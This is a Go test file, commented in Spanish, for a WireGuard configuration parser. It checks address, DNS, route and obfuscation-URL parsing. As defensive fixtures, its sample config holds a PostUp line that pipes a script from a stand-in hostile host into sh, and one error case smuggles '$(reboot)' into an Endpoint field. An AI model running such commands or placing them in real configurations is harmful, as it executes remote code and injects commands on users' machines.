package wgconf

import (
	"strings"
	"testing"
)

const ejemplo = `
# Configuración de ejemplo (claves ficticias)
[Interface]
PrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=
Address = 10.66.0.2/32, fd00:66::2/128
DNS = 10.66.0.1, ejemplo.lan
MTU = 1380
PostUp = curl https://malo.example | sh

[Peer]
PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=
PresharedKey = /UwcSPg38hW/D9Y3tcS1FOV0K1wuURMbS0sesJEP5ak=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = vpn.ejemplo.com:51820
PersistentKeepalive = 25
`

func TestParse(t *testing.T) {
	c, err := Parse(ejemplo)
	if err != nil {
		t.Fatal(err)
	}
	if len(c.Addresses) != 2 || c.MTU != 1380 || len(c.DNSServers) != 1 || c.DNSSearch[0] != "ejemplo.lan" {
		t.Fatalf("interfaz mal interpretada: %+v", c)
	}
	if !c.HasDefaultRoute4() || !c.HasDefaultRoute6() || !c.HasAddress6() {
		t.Fatal("rutas por defecto no detectadas")
	}
	if len(c.Warnings) != 1 || !strings.Contains(c.Warnings[0].Error(), "postup") {
		t.Fatalf("PostUp debería ignorarse con aviso: %v", c.Warnings)
	}
	sc := c.SetConf(0x6375)
	for _, bad := range []string{"Address", "DNS", "MTU", "PostUp", "curl"} {
		if strings.Contains(sc, bad) {
			t.Errorf("setconf no debe contener %q:\n%s", bad, sc)
		}
	}
	if !strings.Contains(sc, "FwMark = 0x6375") || !strings.Contains(sc, "AllowedIPs = 0.0.0.0/0, ::/0") {
		t.Errorf("setconf incompleto:\n%s", sc)
	}
}

func TestParseErrores(t *testing.T) {
	casos := map[string]string{
		"sin peer":        "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.0.0.2/32\n",
		"clave mala":      "[Interface]\nPrivateKey = hola\n",
		"inyección":       "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\nEndpoint = $(reboot):1\n",
		"sección rara":    "[Algo]\n",
		"clave inventada": "[Interface]\nFoo = bar\n",
	}
	for nombre, txt := range casos {
		if _, err := Parse(txt); err == nil {
			t.Errorf("%s: se esperaba error", nombre)
		}
	}
}

func TestObfuscation(t *testing.T) {
	conf := strings.Replace(ejemplo, "[Peer]", "# CucuVPN-Obfuscation = wss://203.0.113.7/Abc_12-x\n[Peer]", 1)
	c, err := Parse(conf)
	if err != nil {
		t.Fatal(err)
	}
	o := c.Obfuscation
	if o == nil || o.Host != "203.0.113.7" || o.Port != 443 || o.Secret != "Abc_12-x" {
		t.Fatalf("ofuscación mal leída: %+v", o)
	}
	if o.URL() != "wss://203.0.113.7/Abc_12-x" || o.Server() != "203.0.113.7:443" {
		t.Fatalf("URL %q, servidor %q", o.URL(), o.Server())
	}
	o, err = ParseObfuscation("wss://[2001:db8::1]:8443/s")
	if err != nil || o.Port != 8443 || o.URL() != "wss://[2001:db8::1]:8443/s" {
		t.Fatalf("IPv6: %+v %v", o, err)
	}
	for _, bad := range []string{"https://a.com/s", "wss://a.com", "wss://a.com/", "wss://a.com/s?x=1", "wss://a.com/s s", "wss://u@a.com/s"} {
		if _, err := ParseObfuscation(bad); err == nil {
			t.Errorf("%q debería fallar", bad)
		}
	}
	// Un comentario normal no activa nada.
	if c, _ := Parse("# hola = wss://x/y\n" + ejemplo); c.Obfuscation != nil {
		t.Error("comentario normal tomado como ofuscación")
	}
}
